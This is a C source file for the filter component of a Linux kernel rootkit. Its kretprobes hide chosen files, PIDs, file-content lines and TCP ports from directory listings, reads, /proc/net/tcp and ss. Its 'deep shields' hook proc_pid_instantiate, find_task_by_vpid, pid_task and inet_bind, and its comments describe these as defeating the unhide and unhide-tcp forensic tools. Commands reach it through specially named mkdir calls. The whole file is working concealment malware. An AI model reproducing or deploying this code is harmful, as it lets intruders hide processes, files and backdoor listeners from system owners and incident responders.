// SPDX-License-Identifier: GPL-2.0
#include "rootkit.h"
#include <linux/dcache.h>
#include <linux/dirent.h>
#include <linux/err.h>
#include <linux/file.h>
#include <linux/in.h>
#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/pid.h>
#include <linux/ptrace.h>
#include <linux/sched.h>
#include <linux/seq_file.h>
#include <linux/skbuff.h>
#include <linux/slab.h>
#include <linux/socket.h>
#include <linux/types.h>
#include <linux/uaccess.h>
#include <net/inet_sock.h>

#ifndef SEQ_START_TOKEN
#define SEQ_START_TOKEN ((void *)1)
#endif

/* Getdents64 filter (files and PIDs) */

struct getdents_data {
	void __user *ubuf;
	int fd;
};

static bool should_hide_dirent(const char *name)
{
	return rk_target_prefix_match(&rk_file_targets, name) ||
	       rk_target_match(&rk_pid_targets, name);
}

static int getdents_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct getdents_data *data;
	struct pt_regs *uregs;

	data = (struct getdents_data *)ri->data;
	uregs = (struct pt_regs *)regs_get_kernel_argument(regs, 0);
	if (!uregs)
		return 1;
	data->fd = (int)uregs->di;
	data->ubuf = (void __user *)uregs->si;
	return 0;
}

static int getdents_return(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct getdents_data *data;
	struct linux_dirent64 *d;
	long total, off, new_total;
	char *kbuf;

	data = (struct getdents_data *)ri->data;
	total = regs_return_value(regs);
	if (total <= 0)
		return 0;

	kbuf = kmalloc(total, GFP_ATOMIC);
	if (!kbuf)
		return 0;

	if (copy_from_user(kbuf, data->ubuf, total)) {
		kfree(kbuf);
		return 0;
	}

	off = 0;
	new_total = total;
	while (off < new_total) {
		unsigned short reclen;

		d = (struct linux_dirent64 *)(kbuf + off);
		reclen = d->d_reclen;
		if (reclen < offsetof(struct linux_dirent64, d_name) + 1 ||
		    reclen > new_total - off ||
		    !memchr(d->d_name, '\0',
			    reclen - offsetof(struct linux_dirent64, d_name))) {
			kfree(kbuf);
			return 0;
		}
		if (should_hide_dirent(d->d_name)) {
			long remaining = new_total - off - reclen;

			if (remaining > 0)
				memmove(kbuf + off, kbuf + off + reclen,
					remaining);
			new_total -= reclen;
		} else {
			off += reclen;
		}
	}

	if (new_total != total) {
		if (copy_to_user(data->ubuf, kbuf, new_total))
			new_total = -EFAULT;
		regs_set_return_value(regs, new_total);
	}

	kfree(kbuf);
	return 0;
}

struct kretprobe rk_getdents_probe = {
    .handler = getdents_return,
    .entry_handler = getdents_entry,
    .data_size = sizeof(struct getdents_data),
    .maxactive = 20,
    .kp.symbol_name = "__x64_sys_getdents64",
};

/* Read filter (content lines) */

struct read_data {
	void __user *ubuf;
	size_t count;
	unsigned int fd;
};

static int read_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct read_data *data;

	data = (struct read_data *)ri->data;
	data->fd = (unsigned int)regs->di;
	data->ubuf = (void __user *)regs->si;
	data->count = (size_t)regs->dx;
	return 0;
}

static int read_return(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct read_data *data;
	struct file *file;
	umode_t mode;
	long total, new_total;
	char *kbuf, *pos;

	data = (struct read_data *)ri->data;
	total = regs_return_value(regs);
	if (total <= 0)
		return 0;

	/* Never rewrite terminal, socket, or pipe streams. Apart from breaking
	 * interactive I/O, returning a shortened protocol frame corrupts it. */
	file = fget(data->fd);
	if (!file)
		return 0;
	mode = file_inode(file)->i_mode;
	if (!S_ISREG(mode) || (mode & 0111)) {
		fput(file);
		return 0;
	}
	fput(file);

	kbuf = kvmalloc(total, GFP_ATOMIC);
	if (!kbuf)
		return 0;

	if (copy_from_user(kbuf, data->ubuf, total)) {
		kvfree(kbuf);
		return 0;
	}

	pos = kbuf;
	new_total = total;

	while (pos < kbuf + new_total) {
		char *nl;
		int line_len;

		nl = memchr(pos, '\n', (kbuf + new_total) - pos);
		if (nl)
			line_len = nl - pos + 1;
		else
			line_len = (kbuf + new_total) - pos;

		if (rk_line_matches(&rk_content_targets, pos, line_len)) {
			long remaining;

			remaining = (kbuf + new_total) - (pos + line_len);
			if (remaining > 0)
				memmove(pos, pos + line_len, remaining);
			new_total -= line_len;
		} else {
			pos += line_len;
		}
	}

	if (new_total != total) {
		if (copy_to_user(data->ubuf, kbuf, new_total))
			new_total = -EFAULT;
		regs_set_return_value(regs, new_total);
	}

	kvfree(kbuf);
	return 0;
}

struct kretprobe rk_read_probe = {
    .handler = read_return,
    .entry_handler = read_entry,
    .data_size = sizeof(struct read_data),
    .maxactive = 20,
    .kp.symbol_name = "ksys_read",
};

/* TCP seq_show filter (ports) */

struct tcp_show_data {
	struct seq_file *seq;
	int saved_count;
	struct sock *sk;
};

static int tcp_show_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct tcp_show_data *data;

	data = (struct tcp_show_data *)ri->data;
	data->seq = (struct seq_file *)regs->di;
	data->saved_count = data->seq->count;
	data->sk = (struct sock *)regs->si;
	return 0;
}

static int tcp_show_return(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct tcp_show_data *data;
	struct inet_sock *inet;
	unsigned short sport;
	char port_str[8];

	data = (struct tcp_show_data *)ri->data;

	if (data->sk == SEQ_START_TOKEN)
		return 0;

	inet = inet_sk(data->sk);
	sport = ntohs(inet->inet_sport);
	snprintf(port_str, sizeof(port_str), "%u", sport);

	if (rk_target_match(&rk_port_targets, port_str))
		data->seq->count = data->saved_count;

	return 0;
}

struct kretprobe rk_tcp4_probe = {
    .handler = tcp_show_return,
    .entry_handler = tcp_show_entry,
    .data_size = sizeof(struct tcp_show_data),
    .maxactive = 20,
    .kp.symbol_name = "tcp4_seq_show",
};

struct kretprobe rk_tcp6_probe = {
    .handler = tcp_show_return,
    .entry_handler = tcp_show_entry,
    .data_size = sizeof(struct tcp_show_data),
    .maxactive = 20,
    .kp.symbol_name = "tcp6_seq_show",
};

/* sock_diag filter (ss/iproute2) */

struct inet_diag_data {
	struct sk_buff *skb;
	unsigned int saved_len;
	bool hide;
};

static int inet_diag_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct inet_diag_data *data = (struct inet_diag_data *)ri->data;
	struct inet_sock *inet = inet_sk((struct sock *)regs->di);
	char port_str[8];

	data->skb = (struct sk_buff *)regs->dx;
	data->saved_len = data->skb->len;
	snprintf(port_str, sizeof(port_str), "%u", ntohs(inet->inet_sport));
	data->hide = rk_target_match(&rk_port_targets, port_str);
	return 0;
}

static int inet_diag_return(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct inet_diag_data *data = (struct inet_diag_data *)ri->data;

	if (data->hide && regs_return_value(regs) == 0 &&
	    data->skb->len > data->saved_len)
		skb_trim(data->skb, data->saved_len);
	return 0;
}

struct kretprobe rk_inet_diag_probe = {
	.handler = inet_diag_return,
	.entry_handler = inet_diag_entry,
	.data_size = sizeof(struct inet_diag_data),
	.maxactive = 64,
	.kp.symbol_name = "inet_sk_diag_fill",
};

/* Deep PID and port shields (direct access, not listings)
 *
 * The filters above all edit what an enumeration returns.  A forensic hunter
 * such as unhide ignores the listing and reaches the object straight through
 * the kernel: it resolves the PID with the PID-targeting syscalls, chdir()s
 * into /proc/<pid> directly, and bind-probes the port.  The four hooks below
 * close those direct paths so a hidden PID and a held port stay concealed from
 * unhide and unhide-tcp, while every non-target lookup is returned untouched.
 */

/* Match a numeric PID against the hidden list by its decimal text, the same
 * form mkdir rklings.h.i.<pid> stored.  A non-positive PID can never be a
 * target, so it is rejected without taking the lock.
 */
static bool rk_pid_is_target(pid_t pid)
{
	char name[RK_NAME_MAX];

	if (pid <= 0)
		return false;
	snprintf(name, sizeof(name), "%d", pid);
	return rk_target_match(&rk_pid_targets, name);
}

/* Match a TCP port against the hidden list by its decimal text, the same form
 * mkdir rklings.h.p.<port> stored.  Port 0 is the "pick a port" wildcard and
 * can never be a hidden target, so it is rejected without taking the lock.
 */
static bool rk_port_is_target(unsigned short port)
{
	char name[RK_NAME_MAX];

	if (port == 0)
		return false;
	snprintf(name, sizeof(name), "%u", port);
	return rk_target_match(&rk_port_targets, name);
}

/* proc_pid_instantiate filter (direct /proc access, from L25)
 *
 * proc_pid_instantiate builds the dentry for one /proc/<pid> directory.  Both
 * the direct-access path (proc_pid_lookup) and the readdir path
 * (proc_fill_cache) reach it, so denying here closes both at their one shared
 * source.  On a match the function has already populated and cached the
 * dentry, so the return handler unhashes it with d_drop and reports
 * ERR_PTR(-ENOENT); the getdents filter above keeps the name out of the
 * listing itself.  This defeats unhide's /proc chdir and opendir tests.
 */

struct proc_instantiate_data {
	struct dentry *dentry;
	bool deny;
};

static int proc_instantiate_entry(struct kretprobe_instance *ri,
				  struct pt_regs *regs)
{
	struct proc_instantiate_data *data;
	struct dentry *dentry;
	char name[RK_NAME_MAX];

	data = (struct proc_instantiate_data *)ri->data;
	data->deny = false;

	dentry = (struct dentry *)regs_get_kernel_argument(regs, 0);
	if (!dentry)
		return 0;

	if (strscpy(name, (const char *)dentry->d_name.name, sizeof(name)) < 0)
		return 0;

	if (rk_target_match(&rk_pid_targets, name)) {
		data->dentry = dentry;
		data->deny = true;
	}

	return 0;
}

static int proc_instantiate_return(struct kretprobe_instance *ri,
				   struct pt_regs *regs)
{
	struct proc_instantiate_data *data;

	data = (struct proc_instantiate_data *)ri->data;
	if (!data->deny)
		return 0;

	d_drop(data->dentry);
	regs_set_return_value(regs, (unsigned long)ERR_PTR(-ENOENT));
	return 0;
}

struct kretprobe rk_proc_instantiate_probe = {
	.handler = proc_instantiate_return,
	.entry_handler = proc_instantiate_entry,
	.data_size = sizeof(struct proc_instantiate_data),
	.maxactive = 40,
	.kp.symbol_name = "proc_pid_instantiate",
};

/* find_task_by_vpid filter (PID-targeting syscalls, from L26)
 *
 * find_task_by_vpid turns a PID number into its task_struct.  getpriority,
 * getpgid, getsid, and the whole sched_* family resolve their PID argument
 * here, so returning NULL for a hidden PID makes every one of those calls
 * report ESRCH.  The entry handler captures the queried PID and arms the denial
 * only when it is one of ours, so every other lookup is untouched.
 */

struct rk_resolver_data {
	bool deny;
};

static int rk_resolver_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct rk_resolver_data *data;
	pid_t vnr;

	data = (struct rk_resolver_data *)ri->data;
	data->deny = false;

	vnr = (pid_t)regs_get_kernel_argument(regs, 0);
	if (rk_pid_is_target(vnr))
		data->deny = true;

	return 0;
}

static int rk_resolver_return(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct rk_resolver_data *data;

	data = (struct rk_resolver_data *)ri->data;
	if (data->deny)
		regs_set_return_value(regs, 0);
	return 0;
}

struct kretprobe rk_resolver_probe = {
	.handler = rk_resolver_return,
	.entry_handler = rk_resolver_entry,
	.data_size = sizeof(struct rk_resolver_data),
	.maxactive = 40,
	.kp.symbol_name = "find_task_by_vpid",
};

/* pid_task filter (signal path, from L26)
 *
 * kill(pid, 0), which unhide uses to probe for a live PID, does not call
 * find_task_by_vpid; it resolves one layer lower, at pid_task.  pid_task is
 * inlined into its callers inside kernel/pid.c, so the resolver probe never
 * sees the signal path, which reaches pid_task from another translation unit.
 * kill(pid, 0) asks for PIDTYPE_PID, so only that type is denied; denying the
 * others would hide the PID from process-group and session machinery it is not
 * the target of.  Keeping this hook armed alongside the proc_pid_instantiate
 * hook also invalidates any pre-cached /proc/<pid> dentry: pid_revalidate sees
 * the task as gone, drops the dentry, and the re-lookup hits the instantiate
 * denial, so no fifth hook is needed.
 */

struct rk_signal_data {
	bool deny;
};

static int rk_signal_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct rk_signal_data *data;
	struct pid *pid;
	enum pid_type type;

	data = (struct rk_signal_data *)ri->data;
	data->deny = false;

	type = (enum pid_type)regs_get_kernel_argument(regs, 1);
	if (type != PIDTYPE_PID)
		return 0;

	pid = (struct pid *)regs_get_kernel_argument(regs, 0);
	if (!pid)
		return 0;

	if (rk_pid_is_target(pid_vnr(pid)))
		data->deny = true;

	return 0;
}

static int rk_signal_return(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct rk_signal_data *data;

	data = (struct rk_signal_data *)ri->data;
	if (data->deny)
		regs_set_return_value(regs, 0);
	return 0;
}

struct kretprobe rk_signal_probe = {
	.handler = rk_signal_return,
	.entry_handler = rk_signal_entry,
	.data_size = sizeof(struct rk_signal_data),
	.maxactive = 40,
	.kp.symbol_name = "pid_task",
};

/* inet_bind filter (bind probe, from L27)
 *
 * unhide-tcp bind-probes every port: it opens a fresh socket and calls bind().
 * A port a real listener holds answers -EADDRINUSE, and unhide-tcp flags a port
 * that is in use but missing from ss.  Rewriting the probe's bind result to 0
 * for a hidden port makes it observe the port as free, so it never cross-checks
 * it against ss.  Nothing in the port table changes: the socket never claimed
 * the port, so the real listener keeps it.  bind() is system-wide, so every
 * non-target bind returns its real result untouched.
 */

struct rk_bind_data {
	bool hide;
};

static int rk_bind_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct rk_bind_data *data = (struct rk_bind_data *)ri->data;
	struct sockaddr_in *addr;

	data->hide = false;

	addr = (struct sockaddr_in *)regs_get_kernel_argument(regs, 1);
	if (!addr || addr->sin_family != AF_INET)
		return 0;

	if (rk_port_is_target(ntohs(addr->sin_port)))
		data->hide = true;

	return 0;
}

static int rk_bind_return(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct rk_bind_data *data = (struct rk_bind_data *)ri->data;

	if (data->hide)
		regs_set_return_value(regs, 0);
	return 0;
}

struct kretprobe rk_bind_probe = {
	.handler = rk_bind_return,
	.entry_handler = rk_bind_entry,
	.data_size = sizeof(struct rk_bind_data),
	.maxactive = 20,
	.kp.symbol_name = "inet_bind",
};

/* Command handlers */

static int cmd_hide_file(const char *arg) { return rk_target_add(&rk_file_targets, arg); }
static int cmd_hide_pid(const char *arg) { return rk_target_add(&rk_pid_targets, arg); }
static int cmd_hide_content(const char *arg) { return rk_target_add(&rk_content_targets, arg); }
static int cmd_hide_port(const char *arg) { return rk_target_add(&rk_port_targets, arg); }

static int cmd_unhide_file(const char *arg) { return rk_target_unhide(&rk_file_targets, arg); }
static int cmd_unhide_pid(const char *arg) { return rk_target_unhide(&rk_pid_targets, arg); }
static int cmd_unhide_content(const char *arg) { return rk_target_unhide(&rk_content_targets, arg); }
static int cmd_unhide_port(const char *arg) { return rk_target_unhide(&rk_port_targets, arg); }

static const struct rk_cmd_entry filter_cmds[] = {
	{ "h.f", cmd_hide_file },      { "u.f", cmd_unhide_file },
	{ "h.i", cmd_hide_pid },       { "u.i", cmd_unhide_pid },
	{ "h.c", cmd_hide_content },   { "u.c", cmd_unhide_content },
	{ "h.p", cmd_hide_port },      { "u.p", cmd_unhide_port },
};

int rk_filter_init(void)
{
	return rk_cmds_register(filter_cmds, ARRAY_SIZE(filter_cmds));
}
